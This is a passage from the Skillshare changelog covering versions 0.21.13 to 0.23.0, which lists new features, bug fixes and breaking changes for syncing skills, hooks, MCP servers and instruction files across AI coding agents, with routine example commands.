- **Desktop app guide** — a new [Desktop App](https://skillshare.runkids.cc/docs/getting-started/desktop-app) page covers installing Skillshare App on macOS, Windows and Linux, in all five documentation languages. The homepage, navigation and README now show the desktop app before the CLI installation. On Apple Silicon Macs:
  ```bash
  brew tap runkids/tap
  brew install --cask skillshare-app
  ```

## [0.23.0] - 2026-10-01

### New Features

#### Hooks

- **Manage native hooks** — `skillshare hooks` keeps named hooks in `hooks.entries` and writes them into each Agent's own hook configuration: Claude Code, Codex, Gemini CLI, Copilot CLI, Cursor, Factory Droid, Qwen Code, Antigravity (and its CLI, `agy`), Pi, Amp and OpenCode, in global and project scope. Each binding keeps that Agent's own event names and format; Skillshare does not translate between Agents. Sync previews every file it changes, keeps your other settings and hooks, reports a hook you edited by hand as a conflict, and backs files up before writing. It never runs a hook or changes an Agent's trust.
  ```bash
  skillshare hooks add check --file ./check.yaml
  skillshare hooks sync --dry-run
  skillshare hooks sync
  skillshare sync --all              # now includes hooks
  ```
- **Import the hooks you already have** — `hooks import --from AGENT` lists that Agent's existing hooks. Saving one takes over those registrations in place, so the next sync does not add a duplicate.
  ```bash
  skillshare hooks import --from claude
  ```
- **Disable, stop managing and restore** — `hooks disable` keeps the definition and removes it from the Agents on the next sync. `hooks remove --keep-files` stops managing a hook and leaves its entries in the Agent files as yours; `hooks import` offers them again. `hooks restore` brings back a backup of an Agent file without touching unrelated later edits.
  ```bash
  skillshare hooks disable check --sync
  skillshare hooks remove check --keep-files
  skillshare hooks restore BACKUP_ID --dry-run
  ```
- **Project hooks from the global config** — `hooks.projects` holds hooks for other project folders, so one sync from the global config reaches each of them.
- **Removal cleans up after itself** — removing a hook deletes a hook file Skillshare created once nothing else is left in it, together with the folders it created that are now empty. Files and folders that existed before, and anything you added, stay.

#### MCP

- **Tool policy per server** — `tools.allow` and `tools.deny` say which of a server's tools reach the model. Write them once; sync translates them into Pi's `toolExposure`, Codex's `enabled_tools` and `disabled_tools`, and Copilot's `tools`. Parts an Agent cannot hold, such as the whole policy for OpenCode and Kilo Code, are named in the sync plan and by `mcp check` instead of being dropped.
  ```bash
  skillshare mcp add github --target pi --target codex --tools-allow 'get_*,search_code' --tools-deny get_secret -- github-mcp
  skillshare mcp edit github --tools-allow ''    # clear the allow list
  ```

#### Dashboard

- **Hooks page** — add and edit hooks by picking each target's documented events, copy commands from another target's tab, or edit the native JSON with completion and checks. Every sync shows a diff of each file it changes. Import lists each target's hooks that Skillshare does not manage yet. Hooks also appear on target and project pages, on the Sync page and in **Settings → Backups**.
- **Clear remove choices** — removing a hook offers **Remove and sync**, **Remove from source only** and **Stop managing**; hovering or focusing a button explains what it does to the target files. In the hook and MCP remove dialogs, **Remove and sync** names the other pending hooks or servers that go out with it.
- **Tools in the MCP server dialog** — load a server's tool list with the dialog's current settings, even before saving, and tick the tools the model gets. The dialog says which selected Agents follow the policy fully, partly or not at all.
- **Plan notices before an MCP sync** — the MCP sync dialog and the Sync page list the plan's notices, such as Pi's built-in MCP needing Pi 0.99.0, before you sync.
- **Open config.yaml at the right place** — the **config.yaml** button in the Hooks and MCP page headers opens **Settings → Files** at the `hooks:` or `mcp:` section. The field panel there explains every `hooks` key.

### Bug Fixes

- **Script installs no longer need administrator access** — `install.sh` now installs to `~/.local/bin` by default; `INSTALL_DIR` still overrides the location. When that folder is not on your PATH, or an older `skillshare` such as `/usr/local/bin/skillshare` comes first, the installer says so and prints the PATH line to add. Remove the old copy (`sudo rm /usr/local/bin/skillshare`) so the new one runs.
- **Stop managing an MCP server works in the dashboard** — **Stop managing** in the MCP remove dialog always failed with a "changed since preview" error. It now succeeds, and its message says the entries stay in the Agent files.
- **Beautify unfolds one-line YAML** — in **Settings → Files**, **Beautify** left a section squeezed onto one line, such as `servers: {docs: {url: …}}`, unchanged and said there was nothing to tidy. It now unfolds nested one-line sections; short lists such as `targets: [claude, codex]` stay on one line.

### Breaking Changes

#### Pi MCP

- **Pi uses only its built-in MCP** — Skillshare now writes Pi's servers only to Pi's own `mcp.json` (`~/.pi/agent/mcp.json`, or `.pi/mcp.json` in a project). It no longer writes for `pi-mcp-adapter` or `pi-mcp-extension`, and the `piExtension` choice is gone. The first sync after upgrading moves your servers: entries Skillshare wrote to `mcp-adapter.json` are removed and written to `mcp.json`, and `pi-mcp-extension` entries are rewritten in place. Entries you added to `mcp-adapter.json` yourself are left alone, and `mcp import --from pi` still reads them.
- **Needs Pi 0.99.0 or later** — Pi added its built-in MCP in 0.99.0. On older Pi the moved servers stop loading until you update Pi. Skillshare does not check Pi's version; the sync that moves servers prints a warning.
- **Remove the old extension from Pi** — if `pi-mcp-adapter` or `pi-mcp-extension` is still installed in Pi, uninstall it. Pi's docs say an installed extension that registers `/mcp` replaces the built-in MCP, and `pi-mcp-adapter` 3.0.0 and later no longer read `mcp.json`.
- **Adapter-only server options are dropped** — Pi's built-in MCP does not read these `piOptions` fields, so the next sync removes them from your config: `approveTools`, `auth`, `bearerToken`, `bearerTokenEnv`, `bearerTokenStore`, `caFile`, `debug`, `exposeResources`, `idleTimeout`, `inheritEnv`, `lifecycle`, `protocolVersion`, `requestHeadersCommand`, `requestTimeoutMs`, `searchKeywords`, `socket`, `tasks`, `toolPrefix`, `trace`.
- **No per-project off switch for Pi** — Pi cannot turn off one global server in one project. The next sync removes `pi` from the targets of `disabled` entries, so that server is on again in that project. To keep a server off for Pi, set `piOptions: {enabled: false}` on a complete entry.
- **`directTools` becomes Pi's exposure** — `directTools: true` becomes `piOptions.exposure: direct`, `"search"` becomes `deferred`, and a list of tool names becomes `piOptions.toolExposure` with those tools `direct`. `mcp.directTools` and a project's default are copied into each Pi server that sets none. `piOptions.includeTools` / `excludeTools` become `tools.allow` / `tools.deny`.
- **Removed flags** — `--pi-extension`, `--direct-tools` and `--pi-options-prune` now fail with a message saying what to use. Use `--pi-options '{"exposure":"direct"}'` or `--pi-options '{"toolExposure":{"TOOL":"direct"}}'` instead of `--direct-tools`. Sync always removes unchanged Pi fields Skillshare wrote earlier, so `--pi-options-prune` is no longer needed.
- **Your config is updated on the first sync** — the old config still loads, and `sync mcp --dry-run` names each retired setting. The first `sync mcp`, `sync --all` or dashboard sync saves `config.yaml` (or the `sources.mcp` file) without them, keeping the previous version in the file history.

## [0.22.2] - 2026-09-30

### New Features

#### MCP

- **Check servers before an Agent starts them** — `skillshare mcp check` tells you whether each server will work as synced: a `fromEnv` variable that is unset, a `command` not found on `PATH`, a remote host that does not resolve, a server an Agent's rule refuses, and an Agent entry that conflicts with the source or is not synced yet. It starts nothing, writes nothing and never prints variable values. It exits 1 when it finds an error, so it fits in scripts. In the global config it also checks the servers under `mcp.projects` and names their project.
  ```bash
  skillshare mcp check
  skillshare mcp check docs github --json
  skillshare mcp check --no-dns    # skip the DNS lookup of remote hosts
  ```
- **Probe servers live** — `mcp check --live` also starts each local server, or sends one request to each remote server, reports its name, version, protocol version and number of tools, and stops it again. A server that needs sign-in is a warning; Skillshare never signs in. Each probe gets 10 seconds, or `--timeout`, and configured values are removed from every message.
  ```bash
  skillshare mcp check --live --timeout 30s
  ```
- **Pi built-in MCP** — Pi 0.99.0 includes MCP, and `piExtension: builtin` syncs servers into `~/.pi/agent/mcp.json` (`.pi/mcp.json` in a project) with no extension to install. `piOptions` takes Pi's per-server fields such as `exposure` and `toolExposure`, and import keeps them. A new server that goes to Pi without a mode now uses `builtin`; before, `mcp add --target pi` without `--pi-extension` failed. Existing servers keep their mode.
  ```bash
  skillshare mcp add docs --url https://example.com/mcp --target pi --pi-options '{"exposure":"deferred"}' --no-tui
  ```
- **Remove cleared Pi settings** — clearing a Pi setting stops managing it and leaves its value in Pi. `--pi-options-prune`, or **Remove cleared settings from Pi** in the dashboard, removes the fields Skillshare wrote that nobody has changed since.
  ```bash
  skillshare mcp edit docs --pi-options '{}' --pi-options-prune --no-tui
  ```

#### Dashboard

- **Check MCP servers** — the MCP page and each project's MCP tab have a **Check** button in the Sync box once there are servers to check. It runs the same check as `mcp check` without `--live`, with a summary above the list and each problem under its server.
- **See every file Sync writes for a server** — **View what each Agent gets** lists the Skillshare source and every target Agent's file, with its path and format (JSON, JSONC, TOML, YAML), and shows the one you pick with syntax highlighting. It counts the files Sync writes and names the scope: global, or the project.
- **Pi settings in the server dialog** — a Pi server chooses its Pi MCP mode, built-in by default, its tool exposure, other Pi settings as JSON, and **Remove cleared settings from Pi**. When a pasted snippet holds one server, the paste tab shows the same Pi settings.
- **Tidier MCP page** — the header keeps only **Import from a target** and **Add server**; **Check** and **Backups and restore** moved into the Sync box. Each server row shows its command next to its name and the Agents it goes to as chips below, and the Pi chip shows the Pi mode. Project MCP tabs use the same rows, and the MCP dialogs are wider.

### Bug Fixes

- **Shell completion matches the CLI** — completion offered commands that did not work: `backup restore` backed up a target named `restore`, `extras mode` only printed help, `install --source` failed as an unknown option, and `hub index --audit-skills` was rejected. Those are gone. bash, zsh, fish, PowerShell and Nushell now complete `mcp check` with `--live`, `--timeout` and `--no-dns`, subcommands such as `backup files` and `audit rules`, and flags no shell offered before.
- **SSH failures say why** — installing or loading a hub over SSH that failed showed only "Could not read from remote repository.". The message now keeps SSH's reason, such as `Permission denied (publickey)`, `Host key verification failed` or an unresolved host, and a denied key suggests `ssh -T user@host`.
- **Dashboard target links open the target** — target rows on the dashboard, the Playful pin notes and the "needs attention" entries opened the target list. They now open that target's page.
- **Chinese dashboard says 目標 and 目标** — buttons and messages such as "從 target 匯入" mixed the English word into Traditional and Simplified Chinese. They now say 目標 and 目标.
- **Hubs page opens on the default hub** — with no default hub saved, the Hubs page opened with nothing selected and Skillshare Hub had no default star, although `search --hub` already falls back to it. The page now stars Skillshare Hub in that case and opens on the default hub when you have no hub of your own.
- **Find skills no longer installs when it finds nothing** — in the Install dialog, **Find skills** on a source with no skills or agents went on to install the whole source as one skill without a `SKILL.md`, and so did **Install** on such a search result. The dialog now says nothing was found and installs nothing.
- **MCP restore preview keeps its size** — switching backups resized the restore dialog while the preview loaded. It now stays the same size.

## [0.22.1] - 2026-09-30

### Bug Fixes

- **Dashboard file editor no longer crashes** — opening a file tab on a target page, such as `APPEND_SYSTEM.md` on `pi`, showed "Something went wrong — Unrecognized extension value in extension set". The dashboard bundled two copies of its code editor library; it now bundles one.

## [0.22.0] - 2026-09-30

### New Features

#### Dashboard

- **Richer markdown preview** — skill and file previews now render HTML such as `<details>`, GitHub alerts, `:::` containers, emoji shortcodes, `==mark==`, `++ins++`, `^sup^` and `~sub~`, and footnote links resolve. HTML goes through a sanitizer, since previews show skills from anyone. Tables no longer squeeze short columns until words break, file previews keep single line breaks as the tool reads them, a leading `---` block counts as frontmatter only when it is YAML, and outside links open in a new tab.
- **Failed sync targets listed first** — when a dashboard sync loses a target, the Sync page now lists each failed target with its part (Skills, Agents, Extras or Config) and error above the other warnings, marks it in the change list, and shows a warning toast instead of **Sync complete**. Each failure gets a plain-language explanation for common causes (a symlink pointing elsewhere, permission denied, a read-only disk, a file where a folder belongs, a missing path, invalid target settings). A skills symlink that points elsewhere offers **Turn on Force**. The **Last sync** card names the failed targets, and the project sync dialog shows the same list instead of a success note.

### Bug Fixes

#### Sync

- **Dashboard sync keeps going after a target fails** — the first skills target that failed stopped a dashboard sync with an error, leaving every later target unsynced and agents, extras and MCP not run. Like `skillshare sync`, the failed target is now reported as `<target>: sync failed: <err>` and the rest still sync; the operation log records it as `partial`.
- **Invalid target settings fail only that target** — one target with invalid settings, such as a path that is a file instead of a folder, or a project target without a path, stopped the whole `sync`, `sync -p` and dashboard sync before anything ran. That target is now skipped with its error and the others still sync.
- **Project dashboard works with a target that has no path** — `skillshare ui -p` would not start, and a running project dashboard failed every request, when a custom target had no `skills.path`. It now starts with a warning, and its sync lists that target as failed.
- **`sync -p agents` checks settings and is logged** — it synced agents into targets with invalid settings and left no entry in `skillshare log`. It now skips those targets, exits non-zero, and logs the run like `sync agents`.
- **Dashboard sync reports every failed target when all fail** — when every skills target failed, the dashboard showed only the first error, and agents, extras and MCP were not synced. It now lists every failed target the same way as a partial failure.
- **Agent failures counted in the operation log** — a target whose agents failed to sync was left out of the sync entry's `targets_failed`, so a partly failed sync could be logged as `ok`. The entry now counts it and lists `failed_targets`.
- **Prune failures reported** — when removing orphaned skills or agents from a target failed, `sync` and the dashboard said nothing and stale links stayed behind. They now show `<target>: agents prune failed: <err>` (or `prune failed` for skills) along with the prune's own warnings.
- **Dashboard respects symlink conflicts** — in symlink mode, a target folder linked somewhere else was replaced by a dashboard sync without the conflict message `skillshare sync` shows. Without **Force** it now fails with `conflict - symlink points to X (use --force to override)`.
- **`sync --all` exits non-zero when an extras target fails** — it printed a warning and exited 0, and with `--json` ignored extras errors entirely. It now fails in text and JSON, global and project, and the dashboard's operation log records extras failures as `partial` instead of `ok`.
- **An extras failure no longer stops a dashboard sync** — the first failed extras target ended the run: the skills result and warnings already on screen were dropped, MCP was never written, and the error named neither the extra nor the target. The sync now finishes and lists every failed extras target.
- **Missing extras source is skipped, not created** — global `sync` and the dashboard created an empty source folder for an extra whose source did not exist, which hid a misconfigured path. Every sync now skips that extra and says `Source directory does not exist: <path>`.
- **Dashboard skips extras targets the agents sync writes** — like the CLI, a dashboard sync no longer writes the `agents` extra into a target folder that the agents sync already manages, so the two stop fighting over it.
- **Context-cost warnings name the right target** — the dashboard's sync warnings showed `{target}` instead of a name, and when several targets tied, listed offenders from a different target than the one named. They now name the target, and ties go to the alphabetically first one with its own offenders.

#### Tracked repositories

- **Unreadable git status no longer treated as clean** — when skillshare could not read a tracked repo's git status (for example, a corrupt index), `update` pulled over it, `uninstall` moved it to trash after a warning, and `status` and `list` showed it as up to date. `update` and `uninstall` now fail that repo with `failed to check git status: <err>` unless `--force`, while other items in the batch still run; `status` and `list` show it as unknown with a warning, and `status --json` reports `"status": "unknown"`. The error now includes what git printed, not just `exit status 128`.
  ```bash
  skillshare update --all --force   # pull even when git status cannot be read
  ```
- **Dashboard checks private repos with your token** — the dashboard's update check fetched without the HTTPS token, so private tracked repos and skills without a pinned branch reported errors that `skillshare check` did not. It now uses the same check as the CLI.

#### Project mode

- **Project uninstall reports the real problem** — every name that could not be resolved was reported as "not found", even when it matched several nested skills or pointed at a file. Project mode now gives the same specific errors as global.
- **Project uninstall logs like global** — the operation log recorded `--help`, dry runs and declined prompts as uninstalls, always with zero succeeded. It now records one entry when the uninstall ran, with the real count, and uninstalls from the project `list` view are logged too.
- **`logs/`, `trash/` and `backups/` stay out of your project's `.gitignore`** — in projects created before 0.17.3, project uninstall added them to the project's own `.gitignore` instead of `.skillshare/.gitignore`.

#### CLI

- **`search` shows mixed-case skill names** — skills named like `MySkill`, which `install` accepts, never appeared in `search` results. Search now uses the same name rule as install.

#### Dashboard

- **Revert on ignore-file tabs** — on the `.skillignore` and `.agentignore` tabs of the Config page, **Revert** reset `config.yaml` and left the ignore file's edits in place. It now resets the file the tab has open.
- **Install dialog marks the right skills as installed** — the dialog matched installed skills by name only, so a skill with the same name from another repo showed as **Installed**. It now matches by source.
- **Path overlap warning translated** — the Sync page showed the overlap warning in English in every language. It is now translated and has a button that opens Health Check.
- **Target-only resources grouped by target** — the Sync page's list of resources that exist only in targets was one comma-joined line. Each target now has its own group with its logo and count.
- **Failed target settings no longer reported as saved** — batch target updates reported success even when saving the settings failed, so an override could disappear on the next reload. They now show the error.
- **Sync page in Chinese, Japanese and Korean** — the Playful theme's handwritten note on the Sync page repeated the subtitle and, with no CJK glyphs in its font, showed as stray large text. It has been removed.
- **Selected tool in Add target** — the picked tool now uses the same highlighted row as the collect and install dialogs, instead of an inset ring.

### Breaking Changes

- **`update` and `uninstall` stop on an unreadable git status** — a tracked repo whose git status cannot be read now fails instead of being treated as clean. Scripts that run `update --all` unattended should expect a non-zero exit for such a repo, or pass `--force` to pull anyway.
- **`sync --all` exits non-zero when an extras target fails** — it used to warn and exit 0. `sync --json` also reports the failure.
- **`sync -p agents` exits non-zero for a target with invalid settings** — it used to sync agents into that target and exit 0.
- **Missing extras sources are no longer created** — sync used to create an empty source folder for an extra whose source did not exist. Create the folder yourself or fix the path in the config.
- **`POST /api/sync` returns 200 when every target fails** — the dashboard API used to answer 500 with the first error. It now returns the usual result with every failed target in `failed`; check that list instead of the status code.

## [0.21.17] - 2026-09-29

### New Features

#### Dashboard

- **Edit Pi's APPEND_SYSTEM.md on its target page** — the `pi` and `omp` target pages have an **APPEND_SYSTEM.md** tab next to the instruction file, so you can edit the text Pi appends to its system prompt without leaving the dashboard. **+** adds a tab for any other file a tool reads, including files in subfolders; the dashboard saves them under the target's `files`. Three tabs show at a time and the rest move to a menu; removing a tab doesn't delete the file. Refs: #301.
  ```yaml
  targets:
    pi:
      files:
        - SYSTEM.md
        - prompts/review.md
  ```
  Paths stay inside the tool's folder (`~/.pi/agent` for pi, `.pi` in a project). **Share with Extras** on a tab opens **Add extra** filled in with the file's folder and name, so one file can be shared across tools.

#### Extras

- **Single-file extras named after their file** — in **Add extra**, a single file's **Name** follows its file name without the extension (`APPEND_SYSTEM.md` gives `APPEND_SYSTEM`) until you type one, and the hint suggests using the file name. Refs: #300.

### Bug Fixes

- **Ticking an Agent after importing from it takes its entry over** — importing an MCP server from an Agent without ticking that Agent, then ticking it later, left the Agent's entry unmanaged: no sync was offered, nothing was recorded in `state.json`, and unticking the Agent removed nothing. The preview now lists the entry as **Take over**; sync records it as managed without changing the file, and unticking the Agent afterwards removes it. A server you turned off in the Agent itself is still never claimed. Refs: #303.
- **MCP tab for `antigravity-cli`** — the `antigravity-cli` target page now has an MCP tab, showing the `~/.gemini/config/mcp_config.json` file it shares with Antigravity.
- **Dialogs keep focus on their first field** — dialogs that focus a field when they open, such as **Add extra**, moved focus to the close button instead.
- **Pi's logo in its brand colors** — Pi now shows its coral, blue and yellow logo instead of a black mark.
- **Sync page lists you can scan** — the expanded **targets in sync** list was one comma-separated line mixing global targets with `<project>@<tool>` ones. It now shows logo chips, global targets apart from each project's. The **ignored** list is grouped by `.skillignore` and `.agentignore` and by folder, so a prefix such as `security/` is written once.

## [0.21.16] - 2026-09-29

### New Features

#### Sync

- **Targets that undo each other's sync** — when two targets sync skills into the same folder with different include or exclude filters, each sync adds what one wants and removes what the other filters out, so `sync` keeps showing the same changes. `sync`, `doctor` and the dashboard's Sync page now name both targets and the folder and suggest keeping one (`universal` when it is one of them); the Sync page has a button that stops syncing skills for the other.
  ```bash
  skillshare target codex --skills=false   # let universal alone write ~/.agents/skills
  ```
  Targets with the same filters in one folder are not reported.

#### Dashboard

- **Plugin version and logo without an Agent** — a plugin added without picking an Agent now shows its version, and the logo from its Codex manifest (`interface.logo`, up to 1MB) in the Plugins list and the add preview, instead of the default icon.

### Bug Fixes

- **No false "also reads" note for a shared folder** — a target sharing its skills folder with another, such as `codex` and `universal` both on `~/.agents/skills`, was told it also reads the other's skills and sees each one twice. It holds one copy, so the note no longer appears.
- **Duplicate skills described accurately** — the dashboard and docs said each skill "shows up twice" when a tool reads two skills folders. Pi keeps the first and warns, and Gemini and others pick one, so they now say the tool finds each skill twice.
- **Antigravity no longer counted as reading `~/.agents/skills`** — Antigravity documents only `~/.gemini/config/skills` as the desktop app's global skills folder, so switching its skills off no longer claims it still sees `universal`'s skills.

## [0.21.15] - 2026-09-29

### New Features

#### Targets

- **Switch skills off for a target** — a target can now stop syncing skills while skillshare keeps managing its agents, MCP servers and instructions. Use it for a tool that also reads another target's folder, such as Pi reading `~/.agents/skills` of `universal`, so each skill no longer shows up twice. Turning skills off saves `skills.enabled: false` and removes only the links into your source: your own skills stay, copies from copy mode are kept and listed apart, and a folder another enabled target writes to is left alone. `sync`, `diff`, `status` and `doctor` then skip the target's skills, and `analyze` counts what the folder still holds.
  ```bash
  skillshare target pi --skills=false --dry-run   # preview what is removed
  skillshare target pi --skills=false
  skillshare target add gemini ~/.gemini/skills --no-skills
  ```
  Turn skills back on with `--skills=true`; the next `skillshare sync` syncs them again. Works in project mode with `-p`.
- **10 more targets** — `autohand-code`, `fx`, `jazz`, `kimchi`, `kimi-code`, `ona`, `posit-assistant`, `qoder-cn`, `reasonix` and `zcode`, with the folders each tool also reads recorded so the dashboard can tell you when two targets overlap.
- **More vendor logos** — more targets show their vendor's colored logo instead of a letter.

#### Dashboard

- **Stop syncing skills from the target page** — **Stop syncing skills** on a target's Skills tab lists what will be removed and what stays before anything changes, and warns when other tools read the same folder and would lose those skills. The dashboard's target list shows such targets as **Skills off**.
- **See who else reads a skills folder** — a target's Skills tab names the targets that stopped syncing skills and read its folder instead, and the other folders a tool also reads, so you can spot skills that load twice.
- **Adding a target shows what it writes** — the add dialog pins `universal` as the shared folder when it is not configured yet, and for the picked tool lists every place skillshare will write: the skills folder (with a switch to add it with skills off), the agents folder, the MCP config and the instruction file.
- **Where a target's AGENTS.md comes from, in one card** — the AGENTS.md tab now shows one card with the shared file the target follows or imports, the other targets using it, and the actions for it. **Change** switches the target to another shared AGENTS.md in place; **Edit** opens the shared file. The tab opens in **Preview** when the file has content, **Show all** expands it to its full length, and **Save** appears once there is something to save.

#### Extras

- **Several single-file extras in one source folder** — in the **Add extra** dialog, a single file's **Source file** is one path: the source folder, then the file name. The folder defaults to the extra's name; click a folder another single-file extra uses, or type a new one, and each extra syncs its own file from it. Project extras now accept `--source` too, relative to the project root, so a project can share a folder the same way. Removing an extra keeps files the others still use. Refs: #300.
  ```bash
  skillshare extras init review -p --source .skillshare/extras/prompts --file review.md --target .pi
  skillshare extras init append -p --source .skillshare/extras/prompts --file append.md \
    --target .pi --as APPEND_SYSTEM.md
  ```

### Bug Fixes

- **Windows paths of single-file extras use backslashes throughout** — the Extras page showed paths such as `~\.pi\agent/APPEND_SYSTEM.md`, with a slash before the file name. Refs: #300.
- **Kilo Code's AGENTS.md location** — the dashboard suggested `~/.kilocode/AGENTS.md`, a folder Kilo never reads. The `kilocode` target now uses `~/.config/kilo/AGENTS.md` globally and `AGENTS.md` in a project, as Kilo documents; **Change location** on its AGENTS.md tab sets another path such as `~/.kilo/AGENTS.md`. Refs: #302.

### Breaking Changes

- **The `zencoder` target moved to `.agents/skills`** — `~/.agents/skills` globally and `.agents/skills` in a project, because Zencoder now documents that location and reads `.zencoder/skills` only for backward compatibility. A global config stores full paths, so an existing one keeps its path. A project config stores target names only, so it follows the new default on its next `sync -p`, which also removes the links skillshare left in the old folder; folders you made by hand there are kept.
- **`replit` is project-only** — Replit documents only the project `.agents/skills` folder, so the target no longer has a global default path. An existing global `replit` target keeps the path in your config.

## [0.21.14] - 2026-09-29

### New Features

#### Install

- **Pin a skill to a tag or commit from its web URL** — the branch, tag or commit SHA after `tree/` or `blob/` in a GitHub URL (`-/tree/` on GitLab, `src/` on Bitbucket) is now the install ref, so a pasted URL installs the version it names. `skillshare update` keeps the pin. A ref the remote no longer has, such as `tree/master/` after a rename to `main`, fails the install instead of falling back to the default branch. Branch names containing `/` are matched against the remote's branches and tags, `tree/HEAD/` links use the default branch, and `--branch` still overrides the URL. Refs: #293.
  ```bash
  skillshare install github.com/team/skills/tree/v1.2.0/skills/foo
  ```
  Skills installed earlier from a `tree/<ref>/` URL got the default branch, and `update` and `skillshare install` from config keep them there.
- **Pin hub entries** — a hub index entry whose `source` names a ref installs that revision for everyone, from `skillshare search --hub` and the dashboard's **Hubs** page. Move the pin by editing the ref in the index. Pinned skills from one repo and ref still share one clone. Refs: #293.
  ```json
  { "name": "reviewer", "source": "github.com/owner/repo/tree/v1.2.0/skills/reviewer" }
  ```

#### Extras

- **Sync any single file** — `skillshare extras init` takes `--file` to sync one file from the source folder instead of the whole folder, and `--as` to give it a different name at the targets. Use `--add-target <path> --as <name>` for a different name per target. `init` only writes the config: it does not create the source file or sync. Refs: #300.
  ```bash
  skillshare extras init pi-prompt --source ~/dotfiles/prompts --file system.md \
    --target ~/.pi/agent --as APPEND_SYSTEM.md
  ```
  In global mode, several single-file extras can share one `--source` folder, each syncing only its own file. `extras list` shows the full source and target file paths, and the `extras init` wizard asks whether to sync a folder or a single file.
- **Single files on the dashboard** — the first Extras tab is now **Folders & files** and lists every extra except shared AGENTS.md files. **Add extra** can create a single file, with a file name per target and `merge`, `copy` or `import` mode.

#### Dashboard

- **One Hubs page for browsing and building** — browsing a hub and building your own are now the same page: your hub is shown the way others will see it and edited in place. Entries can be added from any repository URL, with a branch or tag picked from the remote, and skills added from installed ones keep the version they were installed from.
- **Backups grouped by day** — **Settings → Backup** groups folder backups by day with one compact row per backup. Opening a row lists each folder with its file count and size, and its own **Restore** button. The page says what it is doing while backups load and while **Back up now** runs.

#### Docs site

- **llms.txt for AI tools** — the docs site now serves [`llms.txt`](https://skillshare.runkids.cc/llms.txt), an index of every page, and [`llms-full.txt`](https://skillshare.runkids.cc/llms-full.txt), the full English docs in one file, so you can point an AI assistant at the docs. Both are linked from the site footer.

### Bug Fixes

#### Dashboard

- **Previewing your own hub shows it** — previewing a draft from the hub builder opened an empty "pick a hub" page instead of the draft.
- **Counts of one read correctly** — labels such as "1 skills", "1 of 1 targets" and "1 backups" now use the singular in every language.
- **The dashboard no longer looks stuck after an upgrade** — restarting after `skillshare upgrade` deleted the UI files the upgrade had just downloaded, so the server fetched them from GitHub again. On a slow connection that outlasted the reconnect wait.
- **The project-mode note no longer says Backup is hidden** — **Settings → Backup** appears in project mode, scoped to the project.

### Performance

- **The Backup page opens faster** — each snapshot folder is read once for its size and file count, instead of twice.

## [0.21.13] - 2026-09-28

### New Features

#### Dashboard

- **Choose how each tool gets a shared AGENTS.md** — on **Extras → AGENTS.md**, every connected tool now has a mode dropdown: `import` adds one `@import` line and keeps your own lines, `symlink` links the file, and `copy` writes a copy. Saving the shared file in the dashboard updates the copies right away. Switching back to `import` brings back your own content, including edits you made while in `import` mode. Refs: #299.
  ```bash
  skillshare ui
  ```
- **See what a restore puts back before it happens** — turning a tool off, or **Restore all**, first shows the file the tool will have afterwards, with a diff against what it has now.
- **Move a tool's instruction file** — **Change location** on a target's AGENTS.md tab sets a custom path and file name for any supported tool, not only custom targets. A folder is refused, and the option is off while a shared file is connected.
- **Put a shared AGENTS.md in any folder** — under **Other locations**, **Add location** writes the shared file into a folder that is not in the targets list, under its own name or another one such as `instructions.md`, as `symlink`, `copy` or `import`. Each location has its own mode, and **Remove** shows the restore preview first. In a project, shared files move from the **Folders** tab to the **AGENTS.md** tab, with the same locations relative to the project root. Refs: #299.
- **Preview everywhere, and Cmd/Ctrl+S on the target page** — every box that shows an AGENTS.md has **Preview** and **Source** (or **Edit**) tabs, long lines wrap, and the shared file's card opens in **Preview**. The target page editor saves with Cmd/Ctrl+S and asks before you leave with unsaved edits.
- **Update progress** — the **Updates** tab on **Skills** and **Agents** shows a progress bar, marks the row being updated, and moves blocked or failed updates into their own section with a one-line reason.

#### Backups

- **Manage every backup from Settings → Backup** — the tab now has three sections. **Target folders** lists snapshots with a filter by target or agents, and can delete one. **Files** lists each AGENTS.md, CLAUDE.md or shared-file location skillshare backed up before rewriting it, with each version's reason (converted, `@AGENTS.md` added, edited, collected, overwritten…), a diff preview, and restore. **MCP** lists MCP config backups by agent and what each changed. The tab now appears in project mode too, scoped to the project. Refs: #299.
  ```bash
  skillshare backup files                      # files with backups
  skillshare backup files show ~/.claude/CLAUDE.md
  skillshare backup files restore ~/.claude/CLAUDE.md <id>
  skillshare backup --delete 2026-09-28_10-52-00
  ```
  `skillshare backup files` is now a subcommand; to back up a target named `files`, use `skillshare backup -t files`. In a project, `backup --list -p` and `backup --cleanup -p` work on the project's agent snapshots.

#### Extras

- **Attach a single-file extra under another name** — `--add-target` takes `--as` to pick the file name in the target folder, such as `instructions.md` in a notes folder. `skillshare extras <name> --help` now prints that extra's options.
  ```bash
  skillshare extras personal --add-target ~/work/notes --as instructions.md --mode symlink
  ```

### Bug Fixes

#### Windows

- **AGENTS.md no longer shows up as a folder** — single files were linked with directory junctions, which tools read as a folder. Files are now linked with file symlinks, and when Windows can't create them (Developer Mode off and not an administrator), skillshare writes copies and keeps them up to date instead. The dashboard marks `symlink` as unavailable and explains why. Refs: #299.
- **Junctions are recognized as links again** — since Go 1.23, a junction is no longer reported as a symlink, so skills synced as junctions could be reported as local folders by `status`, `doctor`, `sync` and the dashboard.
- **The AGENTS.md tab shows the file name on Windows** — a target's instructions tab was labeled with the whole Windows path instead of its file name, such as `CLAUDE.md`.

#### Extras

- **One shared file per linked or copied tool** — a tool whose file is a link to, or a copy of, one shared file could also be connected to another shared file. The import line was then written through the link into the other shared file, and every tool reading it picked it up. The dashboard, **Connect all**, `--add-target`, `--mode` and `sync extras` now refuse this and name the file that holds the tool.
- **Your files are kept in more cases** — an instruction file that is a link into your dotfiles is left as it was after restore; a missing end marker no longer duplicates the managed block; replacing a link you pointed elsewhere is reported and recorded; and the managed block follows the file's CRLF line endings.
- **Project imports use relative paths** — in project mode the `@import` line written into a committed `CLAUDE.md` pointed at an absolute path in your home folder. It is now relative to the file, so it works for everyone and after the project moves.
- **Clearer status for single-file extras** — `extras list -p` no longer reports correctly synced relative links as drift; an edited copy shows `modified` and can be collected from the dashboard; an invalid `mode` in `config.yaml` is no longer shown as healthy; and `sync extras --dry-run` says when an edit would be backed up and replaced.
- **`sync extras --json` exits with an error when a target fails** — it used to exit 0 while the plain output exited 1.

#### Dashboard

- **Agents backups can be restored from the dashboard** — restoring a `<target>-agents` snapshot failed with "target not found".
- **Messages about shared AGENTS.md files are translated** — warnings and errors from mode changes, connecting, moving and restoring used to appear in English in every language.
- **Empty rules folders are left out of the read order** — a target's AGENTS.md tab listed `~/.claude/rules/` even when it held no rule files.

#### CLI

- **`NO_COLOR` is honored everywhere** — `status`, `doctor`, `extras list` and about twenty other commands still printed colors with `NO_COLOR` set.

## [0.21.12] - 2026-09-28

### New Features

#### Dashboard

